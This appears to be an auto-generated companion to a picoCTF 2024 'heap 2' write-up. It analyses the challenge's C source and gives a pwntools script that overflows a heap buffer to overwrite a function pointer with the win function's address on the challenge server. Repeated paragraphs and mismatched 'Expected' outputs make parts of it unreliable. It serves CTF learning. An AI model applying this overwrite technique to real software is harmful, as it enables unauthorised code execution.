# heap 2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CE4440677312C41E`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2024/Binary_Exploitation/heap_2.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2024/Binary_Exploitation/heap_2.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/435

## Concept

Challenge link: https://learn.cylabacademy.org/library/435

## Objective

Reproduce the documented solution for heap 2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Analyse the C file
- Analyse the C file (command 2)
- Analyse the C file (command 3)

## Tools

netcat, python, pwntools, objdump, file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/435

**Expected:** Level: Medium
Points: 200
Tags: Binary Exploitation, picoCTF 2024, browser_webshell_solvable, heap
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: ABRXS, PR1OR1TYQ

Description:
Can you handle function pointers?

Download the binary here.
Download the source here.

Connect with the challenge instance here:
nc mimas.picoctf.net 61205
 
Hints:
1. Are you doing the right endianness?

### analysis: Analyse the C file

We start by analysing the rather long C source code. First the main function. Main basically does the following: Initialize the heap by calling the init function Print the menu with the print_menu function Read the menu choice, basically 1-4, and do different things based on the choice The big difference compared to the previous heap challenge is that the check_win function (menu choice 4) is "empty" and will call the address pointed to from the variable x There is also a win function that will

```c
int main(void) {

    // Setup
    init();

    int choice;

    while (1) {
        print_menu();
        if (scanf("%d", &choice) != 1) exit(0);

        switch (choice) {
        case 1:
            // print heap
            print_heap();
            break;
        case 2:
            write_buffer();
            break;
        case 3:
            // print x
            printf("\n\nx = %s\n\n", x);
            fflush(stdout);
            break;
        case 4:
            // Check for win condition
            check_win();
            break;
        case 5:
            // exit
            return 0;
        default:
            printf("Invalid choice\n");
            fflush(stdout);
        }
    }
}
```

### analysis: Analyse the C file (command 2)

We start by analysing the rather long C source code. First the main function. Main basically does the following: Initialize the heap by calling the init function Print the menu with the print_menu function Read the menu choice, basically 1-4, and do different things based on the choice The big difference compared to the previous heap challenge is that the check_win function (menu choice 4) is "empty" and will call the address pointed to from the variable x There is also a win function that will

```c
void check_win() { ((void (*)())*(int*)x)(); }
```

### analysis: Analyse the C file (command 3)

We start by analysing the rather long C source code. First the main function. Main basically does the following: Initialize the heap by calling the init function Print the menu with the print_menu function Read the menu choice, basically 1-4, and do different things based on the choice The big difference compared to the previous heap challenge is that the check_win function (menu choice 4) is "empty" and will call the address pointed to from the variable x There is also a win function that will

```c
void win() {
    // Print flag
    char buf[FLAGSIZE_MAX];
    FILE *fd = fopen("flag.txt", "r");
    fgets(buf, FLAGSIZE_MAX, fd);
    printf("%s\n", buf);
    fflush(stdout);

    exit(0);
}
```

### analysis: Run the binary locally

Next, we run the binary As before, the difference between the memory positions is 32 bytes. The variable x is set to bico and if we try to print the flag we get a segmentation fault since x currently points to an invalid memory address.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/heap_2]
└─$ python -c "print(0x49e6d0 - 0x49e6b0)"
32
```

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/heap_2]
└─$ file chall               
chall: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=d5184d264ae0c1259ba3bb7a1e20fc348b4274b0, for GNU/Linux 3.2.0, with debug_info, not stripped

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/heap_2]
└─$ ./chall                    

I have a function, I sometimes like to call it, maybe you should change it

1. Print Heap
2. Write to buffer
3. Print x
4. Print Flag
5. Exit

Enter your choice: 1
[*]   Address   ->   Value   
+-------------+-----------+
[*]   0x49e6b0  ->   pico
+-------------+-----------+
[*]   0x49e6d0  ->   bico

1. Print Heap
2. Write to buffer
3. Print x
4. Print Flag
5. Exit

Enter your choice:

### analysis: Run the binary locally (command 2)

Next, we run the binary As before, the difference between the memory positions is 32 bytes. The variable x is set to bico and if we try to print the flag we get a segmentation fault since x currently points to an invalid memory address.

```bash
Enter your choice: 3

x = bico

1. Print Heap
2. Write to buffer
3. Print x
4. Print Flag
5. Exit

Enter your choice: 4
zsh: segmentation fault  ./chall
```

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/heap_2]
└─$ file chall               
chall: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=d5184d264ae0c1259ba3bb7a1e20fc348b4274b0, for GNU/Linux 3.2.0, with debug_info, not stripped

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/heap_2]
└─$ ./chall                    

I have a function, I sometimes like to call it, maybe you should change it

1. Print Heap
2. Write to buffer
3. Print x
4. Print Flag
5. Exit

Enter your choice: 1
[*]   Address   ->   Value   
+-------------+-----------+
[*]   0x49e6b0  ->   pico
+-------------+-----------+
[*]   0x49e6d0  ->   bico

1. Print Heap
2. Write to buffer
3. Print x
4. Print Flag
5. Exit

Enter your choice:

### exploitation: Create an exploitation script

We need to know the memory address of the win function in order to call it. This can be done with objdump So the win function is at 0x4011a0. Next, we write a small python script with the help of pwntools to get the flag

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/heap_2]
└─$ objdump -t chall | grep win
00000000004011f0 g     F .text  0000000000000011              check_win
00000000004011a0 g     F .text  0000000000000042              win
```

### exploitation: Create an exploitation script (command 2)

We need to know the memory address of the win function in order to call it. This can be done with objdump So the win function is at 0x4011a0. Next, we write a small python script with the help of pwntools to get the flag

```python
#!/usr/bin/python

from pwn import *

SERVER = 'mimas.picoctf.net'
PORT = 61205

# Set output level (critical, error, warning, info, debug)
context.log_level = "info"

io = remote(SERVER, PORT)

# Select menu option 2 (Write to buffer)
io.sendlineafter(b"Enter your choice: ", b'2')

# Send payload
win_func = 0x4011a0
payload = 32 * b'A' + p64(win_func)
io.sendlineafter(b"Data for buffer: ", payload)

# Select menu option 4 (Print Flag)
io.sendlineafter(b"Enter your choice: ", b'4')
print(io.recvallS())
io.close()
```

### flag_recovery: Get the flag

Finally, we run the script and get the flag For additional information, please see the references below.

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/Binary_Exploitation/heap_2]
└─$ ~/python_venvs/pwntools/bin/python get_flag.py
[+] Opening connection to mimas.picoctf.net on port 61205: Done
[+] Receiving all data: Done (42B)
[*] Closed connection to mimas.picoctf.net port 61205
<REDACTED_FLAG>

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2024/Binary_Exploitation/heap_2.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2024/Binary_Exploitation/heap_2.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
